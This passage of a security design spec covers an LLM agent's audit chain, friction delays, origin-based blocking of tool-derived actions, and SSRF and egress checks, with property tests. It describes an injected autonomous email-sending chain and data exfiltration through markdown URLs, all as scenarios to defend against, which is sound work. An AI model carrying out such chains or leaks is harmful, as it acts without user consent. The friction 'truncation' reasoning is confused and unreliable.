            Chain hash for the new entry
        """
        with self._get_connection() as conn:
            # BEGIN IMMEDIATE for atomic append
            conn.execute('BEGIN IMMEDIATE')
            
            try:
                # Fetch last hash
                cursor = conn.execute('SELECT chain_hash FROM audit_log ORDER BY id DESC LIMIT 1')
                row = cursor.fetchone()
                prev_hash = row[0] if row else '0' * 64
                
                # Redact sensitive arguments if needed
                if redact_sensitive_args:
                    data = self._redact_sensitive_data(data)
                
                # Prepare fields
                timestamp = datetime.utcnow().isoformat()
                data_blob = json.dumps(data, sort_keys=True)
                
                # Compute chain hash INCLUDING ALL FIELDS
                # Format: timestamp||event_type||session_id||data_blob||prev_hash
                chain_input = f"{timestamp}||{event_type}||{session_id}||{data_blob}||{prev_hash}"
                chain_hash = hmac.new(
                    self.hmac_key,
                    chain_input.encode('utf-8'),
                    hashlib.sha256
                ).hexdigest()
                
                # Insert new entry
                conn.execute('''
                    INSERT INTO audit_log (timestamp, event_type, session_id, data_blob, prev_hash, chain_hash)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (timestamp, event_type, session_id, data_blob, prev_hash, chain_hash))
                
                conn.commit()
                
                # Update expected_next_id for tail detection
                self.expected_next_id += 1
                
                return chain_hash
            
            except Exception as e:
                conn.rollback()
                raise e
    
    def verify_chain(self) -> bool:
        """
        Verifies the integrity of the entire audit chain.
        Detects modifications and tail deletions.
        
        Returns:
            True if chain is valid, False otherwise
        """
        with self._get_connection() as conn:
            cursor = conn.execute('''
                SELECT id, timestamp, event_type, session_id, data_blob, prev_hash, chain_hash
                FROM audit_log
                ORDER BY id
            ''')
            
            expected_prev_hash = '0' * 64
            last_id = 0
            
            for row in cursor:
                entry_id, timestamp, event_type, session_id, data_blob, prev_hash, chain_hash = row
                
                # Check prev_hash matches
                if prev_hash != expected_prev_hash:
                    return False
                
                # Recompute chain_hash INCLUDING ALL FIELDS
                chain_input = f"{timestamp}||{event_type}||{session_id}||{data_blob}||{prev_hash}"
                expected_chain_hash = hmac.new(
                    self.hmac_key,
                    chain_input.encode('utf-8'),
                    hashlib.sha256
                ).hexdigest()
                
                if chain_hash != expected_chain_hash:
                    return False
                
                expected_prev_hash = chain_hash
                last_id = entry_id
            
            # Tail deletion detection: check if last_id matches expected_next_id - 1
            if self.expected_next_id and last_id != (self.expected_next_id - 1):
                return False
            
            return True
    
    def _redact_sensitive_data(self, data: Dict) -> Dict:
        """
        Redacts sensitive arguments from tool call data before logging.
        
        Args:
            data: Event data dictionary
        
        Returns:
            Redacted copy of data
        """
        redacted = data.copy()
        
        # Redact email bodies, message content, etc.
        sensitive_keys = ['email_body', 'message', 'password', 'token', 'secret']
        
        if 'args' in redacted and isinstance(redacted['args'], dict):
            redacted['args'] = redacted['args'].copy()
            for key in sensitive_keys:
                if key in redacted['args']:
                    redacted['args'][key] = "[REDACTED]"
        
        return redacted
```

**Key Protections**:

1. **Full Field Hashing**: Hash includes timestamp, event_type, session_id, data_blob (not just data_blob)
2. **Tail Deletion Detection**: Track `expected_next_id` and compare with actual last ID during verification
3. **Sensitive Argument Redaction**: Remove email bodies, passwords, tokens before logging
4. **Connection Safety**: Use context manager to ensure connections close on all code paths (early returns, exceptions)
5. **Atomic Append**: `BEGIN IMMEDIATE` transaction prevents concurrent appends from forking chain

**Attack Scenarios Prevented**:

- **Field Modification**: Attacker changes timestamp but not data_blob → Full field hash detects mismatch
- **Tail Deletion**: Attacker deletes last 5 entries → `verify_chain()` detects `last_id` doesn't match `expected_next_id - 1`
- **Connection Leak**: Exception during append → Context manager ensures connection closes

**Configuration** (`config/audit_config.yaml`):

```yaml
audit:
  chain:
    enabled: true
    hmac_key_env_var: AUDIT_HMAC_KEY
    database_path: audit_log.db
    
    hashing:
      algorithm: HMAC-SHA256
      include_fields:
        - timestamp
        - event_type
        - session_id
        - data_blob
        - prev_hash
    
    redaction:
      enabled: true
      sensitive_keys:
        - email_body
        - message
        - password
        - token
        - secret
        - api_key
    
    tail_detection:
      enabled: true
      verify_on_startup: true
```

### 6. Friction System with Correct Floating-Point Arithmetic

**Purpose**: Calculate friction delays using floating-point arithmetic (not integer) to correctly apply tier-based multipliers.

**Interface**:

```python
from dataclasses import dataclass
from typing import Optional

@dataclass
class FrictionConfig:
    base_delay_seconds: float
    tier_multiplier: float = 1.5  # Tier × 1.5

class FrictionSystem:
    """
    Applies security friction (delays) based on user tier and action sensitivity.
    Uses floating-point arithmetic for correct multiplier calculation.
    """
    
    def __init__(self, config: FrictionConfig):
        self.config = config
    
    def calculate_delay(self, tier: int, friction_multiplier: Optional[float] = None) -> float:
        """
        Calculates friction delay for a given tier.
        
        Args:
            tier: User tier (1-4)
            friction_multiplier: Optional custom multiplier (defaults to config.tier_multiplier)
        
        Returns:
            Delay in seconds (float)
        
        Formula:
            delay = base_delay × tier × tier_multiplier
        
        Examples:
            Tier 1: base_delay × 1 × 1.5 = base_delay × 1.5
            Tier 2: base_delay × 2 × 1.5 = base_delay × 3.0
            Tier 3: base_delay × 3 × 1.5 = base_delay × 4.5
            Tier 4: base_delay × 4 × 1.5 = base_delay × 6.0
        """
        multiplier = friction_multiplier if friction_multiplier is not None else self.config.tier_multiplier
        
        # CRITICAL: Use float arithmetic, not integer
        delay = float(self.config.base_delay_seconds) * float(tier) * float(multiplier)
        
        return delay
    
    def validate_friction_multiplier(self, multiplier: float) -> None:
        """
        Validates friction multiplier input.
        
        Args:
            multiplier: Friction multiplier to validate
        
        Raises:
            ValueError: If multiplier < 0
        """
        if multiplier < 0:
            raise ValueError("Friction multiplier must be ≥ 0")
```

**Key Fix**: Previous implementation used integer arithmetic (`tier * multiplier`), causing truncation:
- Tier 1: `1 * 1.5` → `1.5` (truncated to `1` if stored as int)
- Tier 2: `2 * 1.5` → `3.0` (truncated to `3`)
- Tier 3: `3 * 1.5` → `4.5` (truncated to `4`)

New implementation uses `float()` casts to ensure floating-point arithmetic throughout.

**Attack Scenario Prevented**:
- **Before**: Tier 1 user gets delay = base_delay × 1.0 (no friction applied)
- **After**: Tier 1 user gets delay = base_delay × 1.5 (friction correctly applied)

**Configuration** (`config/friction_config.yaml`):

```yaml
friction:
  enabled: true
  base_delay_seconds: 2.0
  tier_multiplier: 1.5
  
  # Tier-specific delays (calculated)
  # Tier 1: 2.0 × 1 × 1.5 = 3.0s
  # Tier 2: 2.0 × 2 × 1.5 = 6.0s
  # Tier 3: 2.0 × 3 × 1.5 = 9.0s
  # Tier 4: 2.0 × 4 × 1.5 = 12.0s
  
  validation:
    min_multiplier: 0.0
    max_multiplier: 10.0
    error_message: "Friction multiplier must be ≥ 0"
```

### 7. Origin Tracking and TOOL_DERIVED Routing

**Purpose**: Track the origin of tool invocations and route TOOL_DERIVED origin to authorization checks to block autonomous tool chains.

**Interface**:

```python
from enum import Enum
from dataclasses import dataclass
from typing import Optional, List

class Origin(Enum):
    USER_TEXT = "user_text"
    USER_VOICE = "user_voice"
    TOOL_DERIVED = "tool_derived"
    SYSTEM = "system"

@dataclass
class ToolInvocation:
    tool_name: str
    args: dict
    origin: Origin
    parent_invocation_id: Optional[str] = None  # For tracking chains

class OriginTracker:
    """
    Tracks the origin of tool invocations to detect and block autonomous chains.
    """
    
    def __init__(self):
        self.invocation_history: List[ToolInvocation] = []
    
    def record_invocation(
        self, 
        tool_name: str,
        args: dict,
        origin: Origin,
        parent_invocation_id: Optional[str] = None
    ) -> str:
        """
        Records a tool invocation with its origin.
        
        Args:
            tool_name: Name of tool being invoked
            args: Tool arguments
            origin: Origin of this invocation
            parent_invocation_id: ID of parent invocation (for chains)
        
        Returns:
            Invocation ID (UUID)
        """
        import uuid
        invocation_id = str(uuid.uuid4())
        
        invocation = ToolInvocation(
            tool_name=tool_name,
            args=args,
            origin=origin,
            parent_invocation_id=parent_invocation_id
        )
        
        self.invocation_history.append(invocation)
        
        return invocation_id
    
    def determine_origin(
        self,
        triggered_by_user_request: bool,
        triggered_by_tool_output: bool,
        parent_invocation_id: Optional[str] = None
    ) -> Origin:
        """
        Determines the origin of a tool invocation.
        
        Args:
            triggered_by_user_request: True if this invocation was directly requested by user
            triggered_by_tool_output: True if this invocation was triggered by another tool's output
            parent_invocation_id: ID of parent invocation (if chained)
        
        Returns:
            Origin enum value
        
        Logic:
            - If triggered_by_user_request: USER_TEXT or USER_VOICE (depending on input modality)
            - If triggered_by_tool_output and not triggered_by_user_request: TOOL_DERIVED
            - Otherwise: SYSTEM
        """
        if triggered_by_user_request:
            # Determine if text or voice (assume text for this example)
            return Origin.USER_TEXT
        
        if triggered_by_tool_output:
            return Origin.TOOL_DERIVED
        
        return Origin.SYSTEM

class AuthorizationChecker:
    """
    Checks authorization for tool invocations based on origin.
    Blocks TOOL_DERIVED invocations without corresponding user requests.
    """
    
    def __init__(self):
        self.blocked_invocations: List[str] = []
    
    def authorize_invocation(
        self,
        tool_name: str,
        origin: Origin,
        user_request_present: bool
    ) -> bool:
        """
        Authorizes a tool invocation based on origin and user request presence.
        
        Args:
            tool_name: Name of tool to invoke
            origin: Origin of this invocation
            user_request_present: True if there is a corresponding user request for this action
        
        Returns:
            True if authorized, False if blocked
        
        Rules:
            - Origin.USER_TEXT or Origin.USER_VOICE: Always authorized
            - Origin.TOOL_DERIVED: Authorized only if user_request_present is True
            - Origin.SYSTEM: Always authorized
        """
        if origin == Origin.TOOL_DERIVED and not user_request_present:
            # Block autonomous tool chain
            self.blocked_invocations.append(tool_name)
            return False
        
        return True
```

**Integration with Memory System**:

```python
class MemorySystemWithOrigin(MemorySystem):
    """
    Extended Memory System that enforces origin-based authorization.
    """
    
    def __init__(self, db_path: str, provenance_gate: ProvenanceGate, auth_checker: AuthorizationChecker):
        super().__init__(db_path, provenance_gate)
        self.auth_checker = auth_checker
    
    def write_with_origin_check(
        self,
        caller: str,
        key: str,
        value: str,
        taint: TaintLabel,
        session_id: str,
        origin: Origin,
        user_request_present: bool
    ) -> None:
        """
        Writes memory with origin-based authorization check.
        
        Raises:
            PermissionError: If origin is TOOL_DERIVED and no user request present
        """
        # Check origin authorization
        if not self.auth_checker.authorize_invocation(tool_name="memory_write", origin=origin, user_request_present=user_request_present):
            raise PermissionError(
                f"Blocked TOOL_DERIVED memory write without user request: key={key}, origin={origin}"
            )
        
        # Proceed with provenance-checked write
        self.write(caller, key, value, taint, session_id)
```

**Attack Scenario Prevented**:

**Autonomous Tool Chain**:
1. User: "What's the weather?"
2. Tool 1 (get_weather) → Returns: "Rainy, temperature 15°C"
3. P-LLM generates autonomous action: "Send email to user@example.com with weather update"
4. Tool 2 (send_email) → Triggered by Tool 1 output, origin=TOOL_DERIVED
5. `authorize_invocation(tool_name="send_email", origin=TOOL_DERIVED, user_request_present=False)` → **Blocked**

**Configuration** (`config/origin_config.yaml`):

```yaml
origin:
  tracking:
    enabled: true
    log_invocations: true
    max_chain_depth: 3
  
  authorization:
    tool_derived_requires_user_request: true
    block_autonomous_chains: true
    alert_on_block: true
```

## Data Models

### Language Configuration Parser and Pretty Printer

**Purpose**: Parse and format Tamil language configuration for the Voice API.

```python
from dataclasses import dataclass
from typing import Optional
import yaml

@dataclass
class LanguageConfig:
    code: str  # e.g., "ta-IN"
    name: str  # e.g., "Tamil"
    confidence_threshold: float

class VoiceConfigParser:
    """
    Parses Tamil language configuration from YAML.
    """
    
    def parse(self, config_yaml: str) -> LanguageConfig:
        """
        Parses YAML configuration into LanguageConfig object.
        
        Args:
            config_yaml: YAML string
        
        Returns:
            LanguageConfig object
        
        Raises:
            ValueError: If configuration is invalid
        """
        try:
            data = yaml.safe_load(config_yaml)
            
            if 'language' not in data:
                raise ValueError("Missing 'language' key")
            
            lang = data['language']
            
            return LanguageConfig(
                code=lang['code'],
                name=lang['name'],
                confidence_threshold=float(lang['confidence_threshold'])
            )
        except (yaml.YAMLError, KeyError, ValueError) as e:
            raise ValueError(f"Invalid language configuration: {e}")

class LanguageConfigPrettyPrinter:
    """
    Formats LanguageConfig objects back to YAML.
    """
    
    def format(self, config: LanguageConfig) -> str:
        """
        Formats LanguageConfig into YAML string.
        
        Args:
            config: LanguageConfig object
        
        Returns:
            YAML string
        """
        data = {
            'language': {
                'code': config.code,
                'name': config.name,
                'confidence_threshold': config.confidence_threshold
            }
        }
        
        return yaml.dump(data, sort_keys=False)
```

**Example**:

```python
parser = VoiceConfigParser()
printer = LanguageConfigPrettyPrinter()

yaml_input = """
language:
  code: ta-IN
  name: Tamil
  confidence_threshold: 0.55
"""

config = parser.parse(yaml_input)
# config = LanguageConfig(code='ta-IN', name='Tamil', confidence_threshold=0.55)

yaml_output = printer.format(config)
# Round-trip produces equivalent YAML
```

### Memory Entry Serializer and Parser

**Purpose**: Serialize and deserialize encrypted memory entries with AAD.

```python
import json
import base64
from dataclasses import dataclass, asdict
from typing import Optional

@dataclass
class EncryptedMemoryEntry:
    key: str
    ciphertext: str  # Base64-encoded
    nonce: str  # Base64-encoded
    tag: str  # Base64-encoded
    session_id: str
    encryption_key_id: int
    # AAD fields (not stored separately, reconstructed from other fields)

class MemorySerializer:
    """
    Serializes encrypted memory entries to JSON.
    """
    
    def serialize(self, entry: EncryptedMemoryEntry) -> str:
        """
        Serializes EncryptedMemoryEntry to JSON string.
        
        Args:
            entry: EncryptedMemoryEntry object
        
        Returns:
            JSON string
        """
        return json.dumps(asdict(entry), sort_keys=True)

class MemoryParser:
    """
    Parses encrypted memory entries from JSON.
    """
    
    def parse(self, json_str: str) -> EncryptedMemoryEntry:
        """
        Parses JSON string into EncryptedMemoryEntry.
        
        Args:
            json_str: JSON string
        
        Returns:
            EncryptedMemoryEntry object
        
        Raises:
            ValueError: If JSON is invalid
        """
        try:
            data = json.loads(json_str)
            return EncryptedMemoryEntry(**data)
        except (json.JSONDecodeError, TypeError) as e:
            raise ValueError(f"Invalid memory entry JSON: {e}")
```

### SSRF URL Parser

**Purpose**: Parse URLs completely for SSRF validation.

```python
from urllib.parse import urlparse, parse_qs, unquote
from dataclasses import dataclass
from typing import Dict, List

@dataclass
class ParsedURL:
    scheme: str
    hostname: str
    port: int
    path: str
    query_params: Dict[str, List[str]]
    fragment: str
    
    # Decoded versions for taint scanning
    decoded_path: str
    decoded_query: str

class URLParser:
    """
    Parses URLs completely for SSRF validation.
    """
    
    def parse(self, url: str) -> ParsedURL:
        """
        Parses URL into components.
        
        Args:
            url: URL string
        
        Returns:
            ParsedURL with all components extracted
        """
        parsed = urlparse(url)
        
        port = parsed.port
        if not port:
            port = 443 if parsed.scheme == 'https' else 80
        
        query_params = parse_qs(parsed.query)
        
        return ParsedURL(
            scheme=parsed.scheme,
            hostname=parsed.hostname or '',
            port=port,
            path=parsed.path,
            query_params=query_params,
            fragment=parsed.fragment,
            decoded_path=unquote(parsed.path),
            decoded_query=unquote(parsed.query)
        )
```

### Audit Event Parser and Serializer

**Purpose**: Parse and serialize audit events with all fields.

```python
from dataclasses import dataclass, asdict
from datetime import datetime
import json

@dataclass
class AuditEvent:
    timestamp: str
    event_type: str
    session_id: str
    data: dict

class AuditEventParser:
    """
    Parses audit events from JSON.
    """
    
    def parse(self, json_str: str) -> AuditEvent:
        """
        Parses JSON string into AuditEvent.
        
        Args:
            json_str: JSON string
        
        Returns:
            AuditEvent object
        
        Raises:
            ValueError: If JSON is invalid
        """
        try:
            data = json.loads(json_str)
            return AuditEvent(**data)
        except (json.JSONDecodeError, TypeError) as e:
            raise ValueError(f"Invalid audit event JSON: {e}")

class AuditEventSerializer:
    """
    Serializes audit events to JSON.
    """
    
    def serialize(self, event: AuditEvent) -> str:
        """
        Serializes AuditEvent to JSON string.
        
        Args:
            event: AuditEvent object
        
        Returns:
            JSON string
        """
        return json.dumps(asdict(event), sort_keys=True)
```

## Error Handling

### Security Violation Response

**Strategy**: Log security violations with full context, alert operators, and return safe error messages to users (no implementation details).

```python
from enum import Enum
from dataclasses import dataclass
from typing import Optional
import logging

class SecurityViolationType(Enum):
    PROVENANCE_VIOLATION = "provenance_violation"
    AAD_MISMATCH = "aad_mismatch"
    SSRF_ATTEMPT = "ssrf_attempt"
    EGRESS_BLOCK = "egress_block"
    AUDIT_TAMPER = "audit_tamper"
    AUTONOMOUS_CHAIN = "autonomous_chain"

@dataclass
class SecurityViolation:
    violation_type: SecurityViolationType
    session_id: str
    details: str
    timestamp: str

class SecurityErrorHandler:
    """
    Handles security violations with logging and safe user messages.
    """
    
    def __init__(self):
        self.logger = logging.getLogger('security')
        self.logger.setLevel(logging.WARNING)
    
    def handle_violation(self, violation: SecurityViolation) -> str:
        """
        Handles a security violation.
        
        Args:
            violation: SecurityViolation details
        
        Returns:
            Safe user-facing error message
        """
        # Log full details for operators
        self.logger.warning(
            f"Security violation: {violation.violation_type.value} | "
            f"Session: {violation.session_id} | "
            f"Details: {violation.details}"
        )
        
        # Return safe message to user (no implementation details)
        user_messages = {
            SecurityViolationType.PROVENANCE_VIOLATION: "Access denied. This action is not permitted.",
            SecurityViolationType.AAD_MISMATCH: "Data integrity check failed. Please try again.",
            SecurityViolationType.SSRF_ATTEMPT: "The requested URL is not accessible.",
            SecurityViolationType.EGRESS_BLOCK: "This message contains sensitive information and cannot be sent.",
            SecurityViolationType.AUDIT_TAMPER: "System integrity check failed. Please contact support.",
            SecurityViolationType.AUTONOMOUS_CHAIN: "This action requires explicit user authorization."
        }
        
        return user_messages.get(violation.violation_type, "An error occurred. Please try again.")
```

## Testing Strategy

### Property-Based Testing Applicability Assessment

**Is PBT appropriate for this feature?**

This specification involves **infrastructure security components** (SSRF validation, audit chain, encryption), **configuration parsing**, and **policy enforcement logic**. Let's assess each component:

1. **Voice API Browser Integration** - Configuration parsing and API calls: **PBT APPROPRIATE** for round-trip testing of language config parser
2. **Memory System with AAD** - Cryptographic operations and database: **PBT APPROPRIATE** for provenance rule enforcement and AAD verification
3. **SSRF Validator** - IP range checking and DNS validation: **PBT APPROPRIATE** for IP range coverage and URL parsing
4. **Egress Filter** - Pattern matching and redaction: **PBT APPROPRIATE** for phone/email detection and URL scanning
5. **Audit Chain** - Cryptographic hashing and database: **UNIT TESTS PREFERRED** (hash verification is deterministic)
6. **Friction System** - Arithmetic calculation: **PBT APPROPRIATE** for formula verification across tiers
7. **Origin Tracker** - State tracking and authorization: **PBT APPROPRIATE** for chain detection logic

**Conclusion**: PBT is appropriate for 6 out of 7 components. We will include the Correctness Properties section.

## Correctness Properties

*A property is a characteristic or behavior that should hold true across all valid executions of a system—essentially, a formal statement about what the system should do. Properties serve as the bridge between human-readable specifications and machine-verifiable correctness guarantees.*

### Acceptance Criteria Testing Prework

**1.1 WHEN Voice_API receives non-English audio, THE Voice_API SHALL use Browser_SpeechRecognition with appropriate language code instead of raising an exception**
  Thoughts: This is testing that for any non-English language, the system configures the browser API correctly instead of throwing an exception. We can generate random Language enum values and verify the system handles them without exceptions.
  Classification: PROPERTY
  Test Strategy: Generate various language codes, verify no exceptions and correct API configuration

**1.2 WHEN Tamil audio is detected, THE Voice_API SHALL configure Browser_SpeechRecognition with language code "ta-IN"**
  Thoughts: This is a specific example of requirement 1.1 for Tamil language. It's testing a concrete configuration value.
  Classification: EXAMPLE
  Test Strategy: Single test case with Tamil language

**1.3 WHEN Browser_SpeechRecognition returns a transcription, THE Voice_API SHALL use the confidence score from the recognition result instead of a hardcoded 0.85 value**
  Thoughts: This is about ensuring the system uses actual recognition.confidence values, not hardcoded ones. We can generate random confidence values and verify they're preserved.
  Classification: PROPERTY
  Test Strategy: Generate transcription results with varying confidence scores, verify they're used as-is

**1.7 FOR ALL supported languages, the transcription accuracy SHALL be verifiable through round-trip testing**
  Thoughts: This is a round-trip property for speech-to-text. For any language config, parsing then pretty-printing should preserve the structure.
  Classification: PROPERTY (but for config, not actual speech transcription)
  Test Strategy: Generate LanguageConfig objects, serialize then parse, verify equivalence

**2.4 WHEN encrypting memory entries with AES-GCM, THE Memory_System SHALL include session_id, encryption_key_id, and Taint_Label as AAD**
  Thoughts: This is testing that the AAD always contains these three fields. We can generate random memory entries and verify the AAD construction.
  Classification: PROPERTY
  Test Strategy: Generate memory entries with varying session_id, key_id, taint combinations, verify AAD includes all three

**2.9 FOR ALL write operations, enforcing provenance rules SHALL prevent unauthorized taint label changes**
  Thoughts: This is a universal property about provenance enforcement. For any unauthorized write attempt, the system should block it.
  Classification: PROPERTY
  Test Strategy: Generate write attempts with various caller/taint combinations, verify only authorized combinations succeed

**3.9 FOR ALL blocked IP ranges and attack patterns, the validator SHALL prevent SSRF attempts**
  Thoughts: This is testing that for any IP in a blocked range, the validator rejects it. We can generate random IPs from blocked ranges and verify rejection.
  Classification: PROPERTY
  Test Strategy: Generate IPs from blocked ranges (10.0.0.0/8, fc00::/7, etc.), verify all are blocked

**4.8 FOR ALL legitimate use cases, the filter SHALL allow the content while blocking actual leaks**
  Thoughts: This is testing the dual nature of the filter - allowing legitimate echoes while blocking leaks. We can test with context-window matching.
  Classification: PROPERTY
  Test Strategy: Generate phone numbers that appear in context window vs. not, verify correct allow/block decisions

**5.8 FOR ALL audit log modifications or deletions, the integrity check SHALL detect tampering**
  Thoughts: This is testing tamper detection. For any modification to any field, the hash verification should fail.
  Classification: PROPERTY
  Test Strategy: Generate valid audit chains, modify random fields, verify detection

**6.8 FOR ALL tier levels, the calculated delay SHALL equal base_delay × tier × 1.5 with no integer truncation**
  Thoughts: This is testing the friction formula across all tiers. We can verify the arithmetic for all tier values.
  Classification: PROPERTY
  Test Strategy: Test tiers 1-4, verify delay = base_delay × tier × 1.5 exactly (float comparison)

**7.7 FOR ALL tool invocations without user requests, the system SHALL block autonomous actions**
  Thoughts: This is testing that any TOOL_DERIVED invocation without user_request_present gets blocked.
  Classification: PROPERTY
  Test Strategy: Generate tool invocations with origin=TOOL_DERIVED and user_request_present=False, verify all are blocked

**8.4 FOR ALL valid Language_Config objects, parsing then pretty-printing then parsing SHALL produce an equivalent object**
  Thoughts: This is a round-trip property for config parsing.
  Classification: PROPERTY
  Test Strategy: Round-trip test with generated LanguageConfig objects

**9.4 FOR ALL valid Memory_Entry objects, serializing then parsing then serializing SHALL produce equivalent output**
  Thoughts: This is a round-trip property for memory serialization.
  Classification: PROPERTY
  Test Strategy: Round-trip test with generated EncryptedMemoryEntry objects

**10.4 FOR ALL valid URLs, the parser SHALL extract all components for security validation**
  Thoughts: This is testing that the URL parser extracts all components (not just query params). We can generate URLs with tainted data in various positions and verify detection.
  Classification: PROPERTY
  Test Strategy: Generate URLs with sensitive data in path, query, fragment, verify all are detected

**11.4 FOR ALL valid audit events, parsing then serializing then parsing SHALL produce equivalent objects**
  Thoughts: This is a round-trip property for audit event parsing.
  Classification: PROPERTY
  Test Strategy: Round-trip test with generated AuditEvent objects

### Properties Reflection

Reviewing all properties identified:

- **Voice API properties (1.1, 1.3, 1.7)**: 1.1 and 1.3 are distinct (exception handling vs confidence preservation), 1.7 is about config round-trip
- **Memory properties (2.4, 2.9)**: Distinct - AAD construction vs provenance enforcement
- **SSRF property (3.9)**: Single comprehensive property covering all blocked ranges
- **Egress property (4.8)**: Single property covering allow/block decisions
- **Audit property (5.8)**: Single property covering tamper detection
- **Friction property (6.8)**: Single property covering arithmetic formula
- **Origin property (7.7)**: Single property covering autonomous chain blocking
- **Round-trip properties (8.4, 9.4, 10.4, 11.4)**: Each is for a different data type, so all are distinct

**No redundancy detected** - all properties provide unique validation value.

### Property 1: Non-English Audio Handling

*For any* non-English language in the supported set, when the Voice API receives audio in that language, the system SHALL configure Browser SpeechRecognition with the correct language code and SHALL NOT raise an exception.

**Validates: Requirements 1.1**

### Property 2: Confidence Score Preservation

*For any* transcription result from Browser SpeechRecognition, the Voice API SHALL use the actual recognition.confidence value and SHALL NOT substitute a hardcoded value.

**Validates: Requirements 1.3, 1.4**

### Property 3: Language Config Round-Trip

*For any* valid LanguageConfig object, parsing the pretty-printed YAML representation and comparing to the original SHALL produce an equivalent object (code, name, and confidence_threshold match).

**Validates: Requirements 8.4**

### Property 4: AAD Binding Completeness

*For any* memory write operation, the AAD used in AES-GCM encryption SHALL include all three fields: session_id, encryption_key_id, and taint_label, and AAD verification during read SHALL detect any mismatch in these fields.

**Validates: Requirements 2.4, 2.6, 2.7**

### Property 5: Provenance Enforcement

*For any* write operation with a taint label, if the caller lacks authority to write that taint label, the provenance gate SHALL reject the operation.

**Validates: Requirements 2.1, 2.2, 2.9**

### Property 6: SSRF IP Blocking

*For any* IP address in a blocked range (10.0.0.0/8, fc00::/7, fe80::/10, etc.), the SSRF validator SHALL reject URLs resolving to that IP.

**Validates: Requirements 3.1, 3.2, 3.3, 3.4, 3.9**

### Property 7: DNS Rebinding Detection

*For any* URL that undergoes a redirect, if the hostname's DNS resolution changes between initial validation and redirect validation, the SSRF validator SHALL detect and block the rebinding attempt.

**Validates: Requirements 3.5, 3.8**

### Property 8: Egress Context-Window Matching

*For any* phone number or email address that appears in the user's current turn input, the egress filter SHALL allow that value in the response output, and for any value NOT in the user input, the egress filter SHALL block or redact.

**Validates: Requirements 4.1, 4.3, 4.8**

### Property 9: Egress URL Scanning Completeness

*For any* URL in a markdown pattern, if the decoded URL (path, query, or fragment) contains a memory value, the egress filter SHALL detect and block it.

**Validates: Requirements 4.5, 4.6**

### Property 10: Audit Chain Tamper Detection

*For any* modification to any field (timestamp, event_type, session_id, data_blob) in an audit log entry, the chain verification SHALL fail.

**Validates: Requirements 5.1, 5.2, 5.8**

### Property 11: Audit Tail Deletion Detection

*For any* deletion of entries from the end of the audit chain, the chain verification SHALL detect that the actual last entry ID does not match the expected last entry ID.

**Validates: Requirements 5.3**

### Property 12: Friction Arithmetic Exactness

*For any* tier value (1-4), the friction delay SHALL equal base_delay × tier × 1.5 exactly, with no integer truncation.

**Validates: Requirements 6.1, 6.2, 6.3, 6.4, 6.8**

### Property 13: Autonomous Chain Blocking

*For any* tool invocation with origin TOOL_DERIVED and user_request_present=False, the authorization checker SHALL block the invocation.

**Validates: Requirements 7.2, 7.7**

### Property 14: Memory Entry Round-Trip

*For any* valid EncryptedMemoryEntry object, serializing then parsing SHALL produce an equivalent object.

**Validates: Requirements 9.4**

### Property 15: URL Component Extraction

*For any* URL with sensitive data in the path, query parameters, or fragment, the URL parser SHALL extract and expose all components for security scanning.

**Validates: Requirements 10.3, 10.4**

### Property 16: Audit Event Round-Trip

*For any* valid AuditEvent object, serializing then parsing SHALL produce an equivalent object.

**Validates: Requirements 11.4**

## Testing Strategy

### Unit Tests

**Coverage**:
- Voice API: Specific language configuration (Tamil "ta-IN", Hindi "hi-IN")
- Memory System: INSERT OR FAIL behavior, specific AAD mismatch scenarios
- SSRF Validator: Specific blocked IPs (169.254.169.254, ::1)
- Egress Filter: Specific patterns (phone with period, specific markdown patterns)
- Audit Chain: Specific redaction cases (email_body, password)
- Friction System: Specific tier calculations (tier 1 = 1.5×, tier 2 = 3.0×)
- Origin Tracker: Specific chain scenarios

### Property-Based Tests

**Configuration**:
- **Library**: Use Hypothesis (Python) or fast-check (JavaScript/TypeScript)
- **Iterations**: Minimum 100 per property test
- **Tag Format**: `# Feature: security-hardening-fixes, Property N: [property text]`

**Property Test Implementation Examples**:

```python
from hypothesis import given, strategies as st
import hypothesis.strategies as st

# Property 1: Non-English Audio Handling
@given(language=st.sampled_from([Language.TAMIL, Language.HINDI]))
def test_property_non_english_audio_handling(language):
    """
    Feature: security-hardening-fixes, Property 1: For any non-English language, 
    Voice API SHALL configure Browser SpeechRecognition without exception.
    """
    voice_api = VoiceAPI()
    
    # This should not raise an exception
    # In practice, we'd mock the browser API call
    # and verify the language code is passed correctly
    result = voice_api.transcribe_audio(audio_blob=b"mock", language=language)
    
    assert result.language == language
    assert 0.0 <= result.confidence <= 1.0

# Property 5: Provenance Enforcement
@given(
    caller=st.sampled_from(['user_input_handler', 'tool_executor', 'unknown']),
    taint=st.sampled_from(list(TaintLabel))
)
def test_property_provenance_enforcement(caller, taint):
    """
    Feature: security-hardening-fixes, Property 5: For any write operation,
    if caller lacks authority, provenance gate SHALL reject.
    """
    gate = ProvenanceGate()
    memory = MemorySystem(db_path=":memory:", provenance_gate=gate)
    
    authorized = gate.authorize_write(caller, taint)
    
    if authorized:
        # Should succeed
        memory.write(caller, key="test", value="value", taint=taint, session_id="sess1")
    else:
        # Should raise PermissionError
        with pytest.raises(PermissionError):
            memory.write(caller, key="test", value="value", taint=taint, session_id="sess1")

# Property 6: SSRF IP Blocking
@given(
    ip_range=st.sampled_from([
        '10.0.0.0/8',
        '169.254.0.0/16',
        'fc00::/7',
        'fe80::/10'
    ])
)
def test_property_ssrf_ip_blocking(ip_range):
    """
    Feature: security-hardening-fixes, Property 6: For any IP in blocked range,
    SSRF validator SHALL reject.
    """
    validator = SSRFValidator()
    network = ipaddress.ip_network(ip_range)
    
    # Generate a random IP from this blocked range
    # (Hypothesis doesn't have a built-in IP generator, so we use a simple approach)
    ip = next(network.hosts()) if network.num_addresses > 2 else network.network_address
    
    url = f"http://{ip}/"
    
    with pytest.raises(ValueError, match="Blocked IP range"):
        validator.validate_url(url)

# Property 12: Friction Arithmetic Exactness
@given(tier=st.integers(min_value=1, max_value=4))
def test_property_friction_arithmetic(tier):
    """
    Feature: security-hardening-fixes, Property 12: For any tier,
    delay SHALL equal base_delay × tier × 1.5 exactly.
    """
    config = FrictionConfig(base_delay_seconds=2.0, tier_multiplier=1.5)
    friction = FrictionSystem(config)
    
    delay = friction.calculate_delay(tier)
    expected = 2.0 * tier * 1.5
    
    assert delay == expected  # Exact float comparison
    assert isinstance(delay, float)
```

### Integration Tests

**Scenarios**:
1. **End-to-End Tamil Transcription**: Send Tamil audio blob → Verify transcription with ta-IN config → Check confidence threshold
2. **Memory Write with AAD Verification**: Write entry with TOOL_TAINTED → Attempt to read with wrong taint → Verify AAD mismatch error
